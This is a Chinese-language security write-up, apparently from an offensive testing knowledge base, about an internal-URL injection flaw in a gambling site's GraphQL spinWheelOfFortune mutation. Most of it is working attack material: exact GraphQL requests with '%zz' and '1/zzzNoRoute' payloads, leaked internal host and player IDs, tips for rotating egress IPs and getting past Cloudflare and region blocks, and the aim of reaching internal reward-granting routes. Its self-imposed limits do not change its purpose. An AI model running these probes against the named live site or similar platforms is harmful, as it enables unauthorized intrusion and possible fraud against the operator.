# GFR 系博彩 GraphQL `spinWheelOfFortune` / `wheelOfFortuneSpin`：wheelName 直拼内网 POST URL

> 与 kb#1023（`query transactionPaymentHistory` → `platform-api-proxy/payment/brands/transactions/{id}`，GET 侧）、
> kb#1033（`mutation cancelPayout` → 同主机 `/transactions/{id}/cancel`，POST 写侧）为**同一平台不同内网主机、不同根字段的第三个插值入口**：
> 本条内网主机是 `wheel-of-fortune`，出站方法 POST，且**模板无固定后缀、外层无路径段校验**。

## 0. 结论

- `mutation spinWheelOfFortune(wheelName, gameType, multiplier)` 把 `wheelName` 原样拼进内网 URL
  `http://wheel-of-fortune/brands/8/players/{playerId}/game/wheels/{wheelName}` 并**真实以 POST 发出**。
- 别名根字段 `wheelOfFortuneSpin` 与 `spinWheelOfFortune` 是**同一 resolver**（同文档同值骨架逐字节同形，仅 `path` 字段不同）⇒ sink 唯一。
- `%zz` 让 URL 解析器在发请求前失败，400 错误体**逐字回显完整内网模板**：
  主机名 `wheel-of-fortune`、`brand=8`、会话自带的 `playerId` 路径段、`wheels/` 路由。
- 多段值 `1/zzzNoRoute` **原样保留**、在 `wheels/` 之后生成新路径段，并由 `wheel-of-fortune` 自身回
  `No route found for "POST http://wheel-of-fortune/..."` ⇒ ①方法字面为 **POST**；②模板**不带固定后缀**；③请求已穿过拼接层真实到达内网路由层。
- 该 sink **不出现** `Unsafe segment.`（84B）族 ⇒ 无 Empty/Unsafe 外层路径段前置校验
  （与 kb#1023/kb#1033 所在的 payment 路径族强度不同，后者会被前置拦截）。
- 影响（不夸大）：任意持普通玩家会话者可让内网 `wheel-of-fortune` 对 `wheels/` 之后**任意构造路径**发起 POST，
  并借 `parse` / `No route found` / `exception_occurred` 三类回显反推内网 POST 路由是否存在。
  **未穿越到其它主机、未取得任何内网业务数据、未做真实写、零 2xx** ⇒ 定 **medium**。

## 1. 前置条件

- 一个**任意已注册普通玩家会话**：`Cookie: paseto=<PASETO>; auth-token=<AUTH_TOKEN>`。
  该站注册链宽松（kb#515 / kb#1223），"认证级"≈"公网可达"。
- 出口需通过目标地域校验，否则 `403 / 55B` "does not accept visitors from your region" 或 `banned_country`。
- 每请求轮换出口 sid、串行发送、间隔 ≥2.5s；CF challenge / geo403 记为**信道噪声**，换 sid 重试，不计阴性。

## 2. 门禁 4 条（必须同轮全绿，排除 WAF 伪造 200）

```bash
GET  /api/healthz                                        # 200 / 2B   "ok"
POST /graphql {"query":"{__typename}"}                   # 200 / 31B  {"data":{"__typename":"Query"}}
POST /graphql {"query":"{__zzNoFieldCan95x}"}            # 400 / 147B Cannot query field（校验层活跃）
POST /graphql {"query":"{payoutMethods{__typename}}"}    # 无 Cookie → 401 / 167B extensions.category=security
```

会话自证：`query{profileInfo{playerId}}` → 200，playerId 与本次使用账号一致
（另一形态 `query{user{... on Player{id roles login}}}` → `roles=[ROLE_USER,ROLE_PLAYER]`，证明是普通玩家而非 admin）。

## 3. 骨架校准（4 条，缺一即停）

用同站已知的 `transactionPaymentHistory` 四条骨架当"错误族标尺"，确认本轮判据（status / len / sha16 / 错误族）
真实有效、现网未被加固改写，且**新骨架必须与它们逐字节可分**：

```graphql
query($id:String!){transactionPaymentHistory(transactionId:$id){__typename}}
```

| transactionId | 期望回显 |
|---|---|
| `".."` | 400 / 84B `Unsafe segment.`（sha16=1d54772086d27713） |
| `"1"` | 400 / 233B `payment.transaction.unknown`（sha16=1791347d640f2781） |
| `"1/zzzNoRoute"` | 400 / 218B `unknown_path`（sha16=53752847cd29abb4） |
| `"1/confirm"` | 400 / 399B `payment.transaction.preprocessing_failed`（sha16=472421411f2668ad） |

四条全部精确吻合才继续。注意：本轮判据**只用 status/len/sha16/错误族**，
不依赖历史上已漂移的 `'http://'` 回显 / 167B / 176B 等旧字节数。

## 4. 漏洞本体 A：URL 解析器回显完整内网模板

```http
POST /graphql
Cookie: paseto=<OWN>; auth-token=<OWN>
Content-Type: application/json

{"query":"mutation($w:String!,$g:WheelOfFortuneGameTypeEnum!,$m:Decimal!){spinWheelOfFortune(wheelName:$w,gameType:$g,multiplier:$m){__typename}}",
 "variables":{"w":"%zz","g":"FREE","m":"1"}}
```

响应：**HTTP 400 / 436B / sha16=f6feb418fdd10bb4**

```json
{"errors":[{"message":"parse \"http://wheel-of-fortune/brands/8/players/90868288/game/wheels/%zz\": invalid URL escape \"%zz\"",
"locations":[{"line":1,"column":65}],"path":["spinWheelOfFortune"],
"extensions":{"category":"GinApi","code":"E_GFR_SYSTEM_ERROR",
"err":{"Op":"parse","URL":"http://wheel-of-fortune/brands/8/players/90868288/game/wheels/%zz","Err":"%zz"}}}],
"data":{"spinWheelOfFortune":null}}
```

判据：`wheelName` 原样进入 URL；解析器在发请求前失败并**逐字回显完整模板**
（内网主机 `wheel-of-fortune`、`brand=8`、会话自带 `playerId` 段、`wheels/` 路由）。
这条是**最短、最强的插值证明**，不依赖任何历史字节骨架。

## 5. 漏洞本体 B：多段值原样保留 + 方法 POST + 模板无固定后缀

同一文档，仅变量 `w = "1/zzzNoRoute"`：

响应：**HTTP 400 / 533B / sha16=6e4eca77b59dfca0**

```json
{"errors":[{"message":"exception_occurred","locations":[{"line":1,"column":65}],
"path":["spinWheelOfFortune"],"extensions":{"category":"GinApi","code":"E_GFR_SYSTEM_ERROR",
"origin":{"message":"No route found for \"POST http://wheel-of-fortune/brands/8/players/90868288/game/wheels/1/zzzNoRoute\" (from \"https://926verdecasino15.com/graphql\")"},
"previous":[{"message":"No routes found for \"/brands/8/players/90868288/game/wheels/1/zzzNoRoute\"."}]}}],
"data":{"spinWheelOfFortune":null}}
```

四点一起成立：

1. 方法字面为 **POST**（`No route found for "POST http://..."`）；
2. 多段值 `1/zzzNoRoute` **原样保留**，在 `wheels/` 之后产生**新路径段**；
3. 模板**不带固定后缀**（对比 kb#1033 的 `cancelPayout` 模板强制追加 `/cancel`，此处 `wheelName` 位于路径末段，可完整控制其后全部路径）；
4. 请求已穿过拼接层**真实发到内网路由层**（由 `wheel-of-fortune` 服务自身回 `No route found`），
   说明该 sink **无 Empty/Unsafe 路径段前置校验**——84B `Unsafe segment.` 族在此完全不出现。

> 注：`playerId` 段（本例 90868288）由**会话驱动**，不可控；仅 `wheelName` 段可控。

## 6. 同族别名同形（sink 唯一）

把根字段换成 `wheelOfFortuneSpin`，`wheelName="%zz"`：

响应：**HTTP 400 / 436B / sha16=1af79f44e46981be**
`message` 同为 `parse "http://wheel-of-fortune/brands/8/players/90868288/game/wheels/%zz": invalid URL escape`，
仅 `path` 字段由 `spinWheelOfFortune` 变为 `wheelOfFortuneSpin`。

⇒ 两个根字段指向**同一 resolver**，不存在第二条独立 sink；只测一个即可。

## 7. 判据 / 证伪条件

成立需同时看到：

1. `wheelName="%zz"` 回显 `http://wheel-of-fortune/...` 与 `invalid URL escape`；
2. `wheelName="1/zzzNoRoute"` 回显 `No route found for "POST http://wheel-of-fortune/.../wheels/1/zzzNoRoute"`（新路径段原样保留）；
3. 该 sink 不出现 84B `Unsafe segment.`（若出现，说明目标已加固，本条降级为仅信息泄露）。

**证伪条件**（任一满足则本条不成立）：

- `%zz` 不再回显内网 URL / 不再出现 `invalid URL escape`；
- `1/zzzNoRoute` 与基线逐字节同形（无 `No route found`、无新路径段）；
- 该 sink 开始返回 `Unsafe path segment`（外层校验已补上）。

## 8. 影响边界（不夸大）

| 已确认 | 未取得 |
|---|---|
| 内网主机名 `wheel-of-fortune` | 穿越到其它内网主机 |
| `brand=8`、自身 `playerId` 路径段 | 任何内网业务数据 / 余额 / 记录 |
| 出站方法 **POST** | 任何真实写（零 2xx） |
| `wheels/` 之后路径段完全可控 | 触达 grant/credit/claim 类奖励路由（本轮未证明存在） |
| 三类回显构成内网 POST 路由存在性 oracle | — |

定 **medium**：强度高于既有 `wheel-of-fortune` 读侧 sink（后者是 GET 且位于固定 templates 内），
因为本条出站方法是 POST、无固定后缀、路径段完全可控——**一旦该主机存在 grant/credit/claim 类 POST 路由即为奖励物化入口**；
但本轮未证明可触达此类路由，故不升级。

## 9. 与同族条目的关系（查重结论）

| 条目 | 内网主机 | 根字段 | 方法 | 外层路径段校验 |
|---|---|---|---|---|
| kb#1023 | `platform-api-proxy` | `transactionPaymentHistory` | GET | 有（`Unsafe path segment`） |
| kb#1033 | `platform-api-proxy` | `cancelPayout` | POST（固定 `/cancel` 后缀） | 有（可用百分号编码绕） |
| **本条** | **`wheel-of-fortune`** | `spinWheelOfFortune` / `wheelOfFortuneSpin` | **POST（无后缀）** | **无** |

三者主机、resolver、路径模板均不同，是三个独立插值入口，不构成重复。

## 10. 失败常见原因

| 现象 | 原因 |
|---|---|
| 401 `category=security` | Cookie 未带/过期；本接口用 **Cookie paseto**，不是 `X-Paseto` 头 |
| 400 `Cannot query field spinWheelOfFortune` | 该环境无此 mutation（版本/子图不同），本条不适用 |
| 400 且 message 提示 `WheelOfFortuneGameTypeEnum` 枚举值非法 | `gameType` 值域不同，先查 schema 再用 `FREE` |
| `banned_country` / 403 / 55B region | 出口地域不符，换允许地域出口重试（信道噪声，不计阴性） |
| CF challenge / 403 边缘页 | 信道问题，换 sid 重试，先复跑 §2 门禁 |
| 200 但不是 JSON | 落到 WAF/边缘页，结论无意义 |
| `%zz` 只回统一兜底错误 | 目标已加固或该租户实现不同，按 §7 判证伪 |

## 11. 方法论增量：用良性值测业务语义 ≠ 排除插值面

既有结论（fact#61114）只测了 spin 的**业务语义**（`wheelOfFortuneFreeGames("default")` 回 `quantity:0`、
spin 回 `postconditions` 错误），用的是良性值 `default`，因此**从未暴露该 sink**。
本轮证明 `spinWheelOfFortune` 的 `wheelName` 与已证 sink 同族且强度更高（无外层校验 + POST + 无后缀）。

> 教训：**"业务轴已收口"只对业务语义成立，不覆盖 URL 插值面。**
> 对任何接收字符串并转发到后端的 resolver，除业务值外必须补一发 `%zz`（URL 解析器回显）
> 与一发多段值（`1/zzzNoRoute`，验证是否原样保留 + 方法 + 后缀）。

## 12. 纪律

只打主站及其同源/同后端；只用自有会话与自有 `playerId`；
`wheelName` 只用 `%zz` / `1/zzzNoRoute` 这类伪值，**不执行任何真实 spin 业务调用、不触发任何奖励物化**；
零真实充值/提现/下单/投注；
**绝不直连** `wheel-of-fortune`（或响应里出现的任何内网主机），主机名仅作响应字符串记录。